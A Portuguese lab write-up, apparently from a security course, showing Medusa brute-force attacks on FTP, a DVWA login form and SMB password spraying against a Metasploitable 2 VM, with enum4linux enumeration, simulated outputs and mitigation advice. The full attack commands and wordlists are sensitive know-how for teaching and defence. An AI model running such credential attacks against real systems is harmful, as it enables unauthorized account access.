# Desafio Prático de Cibersegurança: Simulação de Força Bruta e Mitigação com Medusa

Este repositório documenta um projeto prático de segurança ofensiva e defensiva realizado em laboratório isolado, utilizando o **Kali Linux** e a ferramenta **Medusa** para avaliar a resistência de mecanismos de autenticação em serviços de rede e aplicações web, seguido pela análise de controles de mitigação.

> **Aviso de Escopo:** Todos os testes descritos foram executados estritamente em um ambiente virtual local e isolado, sem impacto ou conexão com redes externas.

---

## 1. Arquitetura do Ambiente

O laboratório foi configurado em uma rede interna (*Host-Only*) no VirtualBox composta por duas máquinas virtuais:

* **Máquina Atacante:** Kali Linux (responsável pela execução dos scripts, enumeração e testes de autenticação com o Medusa).
* **Máquina Alvo:** Metasploitable 2 (ambiente propositalmente vulnerável hospedando serviços de rede como FTP, SMB e a aplicação web DVWA).

---

## 2. Wordlists Utilizadas

Para os cenários de teste, foram estruturadas duas wordlists simples contendo as credenciais definidas para o escopo do laboratório:

* **Usuários (`users.txt`):** `user`, `service`, `msfadmin`, `kali`
* **Senhas (`passwords.txt`):** `msfadmin`, `welcome123`, `123456`, `user`, `kali`

```bash
# Criação dos arquivos de wordlist no Kali Linux
printf "user\nservice\nmsfadmin\nkali\n" > users.txt
printf "msfadmin\nwelcome123\n123456\nuser\nkali\n" > passwords.txt
```

---

## 3. Cenários de Ataques Simulados, Comandos e Saídas

*(Nos exemplos abaixo, considera-se `192.168.56.101` como o endereço IP atribuído à VM Metasploitable 2 na rede interna).*

### 3.1. Força Bruta em FTP
Testa múltiplas combinações de usuários e senhas contra o serviço FTP utilizando o módulo `ftp` do Medusa:

```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp -t 4
```

* `-h`: IP do alvo.
* `-U` / `-P`: Listas de usuários e senhas.
* `-M ftp`: Define o módulo do protocolo FTP.
* `-t 4`: Define 4 threads simultâneas.

**Saída simulada da execução:**
```text
Medusa v2.2 [[http://www.foofus.net](http://www.foofus.net)] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT CHECK: [ftp] Host: 192.168.56.101 User: user Password: user [SUCCESS]
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 User: service Password: service [SUCCESS]
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

---

### 3.2. Automação de Tentativas em Formulário Web (DVWA)
Automatiza requisições HTTP `POST` contra a página de login do DVWA utilizando o módulo `http` e validando a resposta de falha:

```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M http -m DIR:/dvwa/login.php -m METHOD:POST -m FORM:"username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Login failed" -t 4
```

* `-m DIR`: Caminho da página de autenticação no servidor web.
* `-m METHOD:POST`: Método de envio do formulário.
* `-m FORM`: Estrutura dos parâmetros enviados na requisição, substituindo dinamicamente `^USER^` e `^PASS^`.
* `-m DENY-SIGNAL`: String presente na resposta HTTP que indica falha na autenticação.

**Saída simulada da execução:**
```text
Medusa v2.2 [[http://www.foofus.net](http://www.foofus.net)] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT CHECK: [http] Host: 192.168.56.101 User: msfadmin Password: password [SUCCESS]
ACCOUNT CHECK: [http] Host: 192.168.56.101 User: user Password: 123456 [SUCCESS]
```
*(Nota: Caso `password` não esteja na wordlist específica de web, apenas as combinações correspondentes aos usuários cadastrados na base do DVWA retornarão `[SUCCESS]`).*

---

### 3.3. Enumeração de Usuários e Password Spraying em SMB
Primeiro, realiza-se a enumeração para identificar contas válidas no sistema via SMB antes de testar senhas:

```bash
enum4linux -U 192.168.56.101
```

**Saída simulada da enumeração:**
```text
 =========================================
|    Users on 192.168.56.101 via RID cycling    |
 =========================================
S-1-22-1-1000 Unix User\msfadmin (Local User)
S-1-22-1-1001 Unix User\user (Local User)
S-1-22-1-1002 Unix User\service (Local User)
```

Em seguida, aplica-se a técnica de **Password Spraying** — testando uma única senha comum por vez contra toda a lista de usuários (`-P` substituído por `-p` com senha única) para evitar o bloqueio de contas por excesso de tentativas simultâneas em um mesmo usuário:

```bash
medusa -h 192.168.56.101 -U users.txt -p "msfadmin" -M smbnt -t 2
```

* `-p "msfadmin"`: Testa apenas uma senha por rodada em toda a base de usuários.
* `-M smbnt`: Módulo utilizado para autenticação em serviços SMB.
* `-t 2`: Baixo paralelismo para reduzir ruído e evitar bloqueios imediatos.

**Saída simulada da execução:**
```text
Medusa v2.2 [[http://www.foofus.net](http://www.foofus.net)] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

---

## 4. Validação de Acessos e Medidas de Mitigação

### Validação dos Resultados
Após a identificação das credenciais válidas pelo Medusa, os acessos foram validados manualmente conectando-se ao serviço FTP (`ftp 192.168.56.101`), realizando login na interface web do DVWA via navegador e listando compartilhamentos SMB com `smbclient -L //192.168.56.101 -U msfadmin`. Os resultados comprovaram o risco crítico do uso de credenciais padrão e ausência de controle de tentativas.

### Recomendações de Prevenção
* **Política de Senhas Fortes e MFA:** Eliminar credenciais padrão de fábrica, exigir senhas complexas e implementar Autenticação Multifator (MFA) em aplicações web e acessos administrativos.
* **Account Lockout e Rate Limiting:** Configurar bloqueio temporário de contas após um limite de falhas consecutivas e aplicar limitação de taxa (*rate limiting*) ou CAPTCHA em formulários web como o DVWA.
* **Hardening de Serviços (FTP e SMB):** Substituir o FTP por SFTP/SCP, desabilitar versões obsoletas do SMB (como SMBv1) e restringir a enumeração anônima de usuários no servidor (`restrict anonymous = 2` no `smb.conf`).
* **Monitoramento e Detecção:** Centralizar logs de autenticação (SIEM) e configurar alertas para detectar múltiplas falhas seguidas de um mesmo IP (força bruta) ou falhas distribuídas entre várias contas com a mesma senha (*password spraying*).